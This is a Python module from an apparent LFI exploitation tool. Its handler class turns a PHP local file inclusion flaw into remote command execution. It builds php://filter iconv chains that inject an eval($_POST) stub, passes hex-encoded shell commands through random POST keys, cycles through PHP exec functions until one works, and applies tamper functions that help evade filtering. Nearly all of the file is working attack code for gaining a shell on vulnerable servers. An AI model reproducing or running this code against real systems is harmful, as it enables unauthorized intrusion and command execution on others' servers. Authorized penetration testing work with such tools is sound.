# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import random
import base64
from lib.os_shell.base import BaseRceHandler
from lib.techniques.base import combine_injection
from lib.tamper import apply_tampers
from lib.logger import random_string


class PhpFilterHandler(BaseRceHandler):
    """RCE via php://filter iconv chain prepend.

    When the target's ``include()`` or ``require()`` executes the
    content (not just reads it), we can prepend PHP code via iconv
    chain and pass commands through POST parameters.

    The iconv chain is kept as short as possible::

        <?php eval($_POST[N]);?>

    Exec logic, output markers, and the actual command are all sent
    via POST — two randomly-keyed parameters per request:

    - ``POST[N]`` = PHP code with ``chr()``-based markers (quote-free)
    - ``POST[M]`` = hex-encoded shell command

    Both N and M are random integers in 100-999 to avoid collisions
    with the target application's own parameters.  This avoids long
    iconv chains (which can corrupt on Windows/old PHP) and
    quote-escaping issues (magic_quotes, WAF).
    """

    EXEC_FUNCS = ['passthru', 'system', 'shell_exec', 'exec',
                   'popen', 'proc_open']

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._filter_chain = None
        self._is_executable = None
        self._exec_func = None
        self._eval_key = None
        self._cmd_key = None
        self._wrapper_target = self.finding.extra.get(
            'wrapper_target', self.config.php_wrap_target)

    def setup(self):
        self._is_executable = self._test_executable()
        if not self._is_executable:
            self.logger.info(
                "php://filter is read-only (not executable)")
            return False

        self.logger.info(
            "php://filter is executable — building iconv chain "
            "for os-shell", bold=True)

        if not self._build_eval_chain():
            self.logger.warning(
                'failed to build eval iconv chain')
            return False

        for func_name in self.EXEC_FUNCS:
            test_marker = random_string()
            output = self._exec_with(
                func_name, f'echo {test_marker}')
            if output and test_marker in output:
                self._exec_func = func_name
                self.logger.info(
                    f'using {func_name}() via eval iconv chain',
                    bold=True)
                return True
            self.logger.debug(
                f'{func_name}: test failed (likely disabled)')

        self.logger.warning(
            'all exec functions appear disabled')
        self._filter_chain = None
        return False

    def execute(self, cmd):
        if not self._filter_chain or not self._exec_func:
            return None
        return self._exec_with(self._exec_func, cmd)

    def _test_executable(self):
        """Test if php://filter content gets PHP-parsed."""
        from lib.php_wrapper import build_iconv_chain

        exec_marker = random_string()
        php_code = f'<?php echo "{exec_marker}";; //'
        assert len(php_code) == 24

        try:
            chain = build_iconv_chain(php_code)
        except Exception as e:
            self.logger.debug(f"iconv chain build failed: {e}")
            return False

        payload = chain + self._wrapper_target
        resp = self._send_lfi(payload)

        if resp == 'Q' or resp is None:
            return False

        body = resp.body
        if exec_marker in body and '<?php' not in body:
            return True

        return False

    def _build_eval_chain(self):
        """Build the shortest possible eval iconv chain.

        Tries ``<?php eval($_POST[N]);?>`` with random keys in
        100-999 and trailing-space padding until a base64-safe
        variant is found.
        """
        from lib.php_wrapper import build_iconv_chain

        for _ in range(900):
            key = random.randint(100, 999)
            for pad in range(20):
                sp = ' ' * pad
                php_code = (
                    f'<?php eval($_POST[{key}]);{sp}?>')
                b64 = base64.b64encode(
                    php_code.encode()).decode().rstrip('=')
                if '+' in b64 or '/' in b64:
                    continue
                try:
                    chain = build_iconv_chain(php_code)
                except Exception:
                    continue
                self._filter_chain = chain
                self._eval_key = str(key)
                cmd_key = key
                while cmd_key == key:
                    cmd_key = random.randint(100, 999)
                self._cmd_key = str(cmd_key)
                self.logger.debug(
                    f'eval chain built (eval_key={key}, '
                    f'cmd_key={self._cmd_key}, pad={pad})')
                return True

        self.logger.debug(
            'eval chain: no safe base64 for any key')
        return False

    def _exec_with(self, func_name, cmd):
        """Run *cmd* through eval($_POST[N]) with the given function.

        POST[eval_key] = quote-free PHP (markers via ``chr()``)
        POST[cmd_key]  = hex-encoded shell command
        """
        from urllib.parse import quote

        pre = self._chr_expr(self.prefix_marker)
        suf = self._chr_expr(self.suffix_marker)
        k = self._cmd_key

        cmd_expr = f'hex2bin($_POST[{k}])'
        exec_part = self._php_exec_code(func_name, cmd_expr)

        eval_code = f'echo {pre};{exec_part};echo {suf};die;'
        cmd_hex = cmd.encode().hex()
        post_param = (
            f'{self._eval_key}={quote(eval_code)}'
            f'&{self._cmd_key}={cmd_hex}')

        payload = self._filter_chain + self._wrapper_target
        full_payload = (self.config.prefix + payload
                        + self.config.suffix)
        full_payload = apply_tampers(
            self.config.tamper_names, full_payload)
        test_case = combine_injection(
            full_payload, self.inject_idx, self.parts)

        self.logger.payload(test_case)

        if self.finding.http_method == 'GET':
            orig_post = self.config.target.post_data.replace('*', '')
            if orig_post:
                full_post = f'{orig_post}&{post_param}'
                extra = {}
            else:
                full_post = post_param
                extra = {'Content-Type':
                         'application/x-www-form-urlencoded'}
            resp = self.client.send_request(
                url_override=test_case,
                method_override='POST',
                post_override=full_post,
                extra_headers=extra)
        else:
            post_body = f'{test_case}&{post_param}'
            resp = self.client.send_request(
                post_override=post_body)

        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return self._extract_output(resp.body)

    @staticmethod
    def _chr_expr(s):
        """Convert string to PHP chr() concatenation (quote-free)."""
        return '.'.join(f'chr({ord(c)})' for c in s)
